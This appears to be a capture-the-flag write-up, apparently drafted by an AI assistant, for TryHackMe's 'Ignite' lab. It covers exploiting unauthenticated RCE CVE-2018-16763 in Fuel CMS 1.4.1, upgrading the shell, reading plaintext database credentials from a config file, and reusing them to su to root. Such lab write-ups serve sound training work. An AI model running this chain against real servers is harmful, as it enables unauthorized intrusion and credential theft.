# TryHackMe Ignite Writeup

## Overview

Ignite is an easy-level Linux target on TryHackMe. The target runs **Fuel CMS 1.4.1**, with port 80 open and serving Apache httpd 2.4.18 (Ubuntu). The core exploitation chain is: **unauthenticated RCE (CVE-2018-16763) → obtain www-data shell → read database configuration file → credential reuse → su root**.

---

## 1. Enumeration

### Nmap Scan

```bash
nmap -A -p- <TARGET_IP>
```

Key findings:

| Port | Service | Version |
|---|---|---|
| 80/tcp | http | Apache httpd 2.4.18 (Ubuntu) |

- Page title: `Welcome to FUEL CMS`
- `robots.txt` exposes: `Disallow: /fuel/`

### Web Enumeration

Visiting the target's port 80 reveals the Fuel CMS homepage, which directly displays:
- CMS version: **1.4**
- Admin panel path: `/fuel/`
- Default credentials: `admin:admin`

---

## 2. Exploitation — CVE-2018-16763

### Vulnerability Principle

Fuel CMS 1.4.1 has an unauthenticated RCE vulnerability in the `/fuel/pages/select/` endpoint's `filter` parameter, which is passed unsanitized to PHP's `eval()` function, allowing arbitrary command execution.

### Exploit Script

The exploit you found (CovertOperation/Fuel-CMS-1.4.1) is based on the public PoC for CVE-2018-16763. The original Exploit-DB entry is **47138.py**.

**Usage** (adjusted for your environment):

```bash
# Assume the script is saved locally and dependencies are installed
python3 exploit.py -t http://<TARGET_IP>
```

After successful exploitation, you obtain a shell as `www-data`:

```bash
$ whoami
www-data
$ pwd
/var/www/html
$ ls
README.md  assets  composer.json  contributing.md  fuel  index.php  robots.txt
```

This matches the results in your screenshot.

### Shell Stabilization

The initial shell may not support `su` or interactive commands. Upgrade to a complete TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## 3. Privilege Escalation — Credential Reuse

### Read Database Configuration File

Fuel CMS stores database credentials in plaintext within the web root:

```bash
cat /var/www/html/fuel/application/config/database.php
```

Key content:

```php
'username' => 'root',
'password' => 'mememe',
'database' => 'fuel_schema',
```

### Switch to Root

The system root password reuses the MySQL root password. Execute:

```bash
su root
# Enter password: mememe
```

After success:

```bash
root@ubuntu:~# id
uid=0(root) gid=0(root) groups=0(root)
```

### Retrieve Flags

```bash
# User flag
cat /home/www-data/flag.txt

# Root flag
cat /root/root.txt
```

---

## 4. Key Takeaways

| Vulnerability | Type | Impact |
|---|---|---|
| CVE-2018-16763 | Unauthenticated RCE | Direct www-data shell |
| Plaintext database credentials | CWE-256 | Leakage of MySQL root password |
| Password reuse | CWE-521 | MySQL root password = system root password |

**Core lesson**: The essence of this privilege escalation is not exploiting a kernel or SUID vulnerability, but **credential reuse**. The database configuration file is located within the web root, and any file-read vulnerability can expose it; the database root password is the same as the system root password, collapsing two privilege boundaries into one.

---

## 5. Reference Materials

- Exploit-DB 47138: `https://www.exploit-db.com/exploits/47138`
- CVE-2018-16763 NVD: `https://nvd.nist.gov/vuln/detail/CVE-2018-16763`
- The GitHub repository you found: `https://github.com/CovertOperation/Fuel-CMS-1.4.1`

---

**GitHub README suggestion**: Place the above content in `README.md`, with a directory structure like:

```
Ignite-THM-Writeup/
├── README.md
├── exploit/
│   └── exploit.py
└── screenshots/
    ├── nmap.png
    ├── shell.png
    └── root.png
```
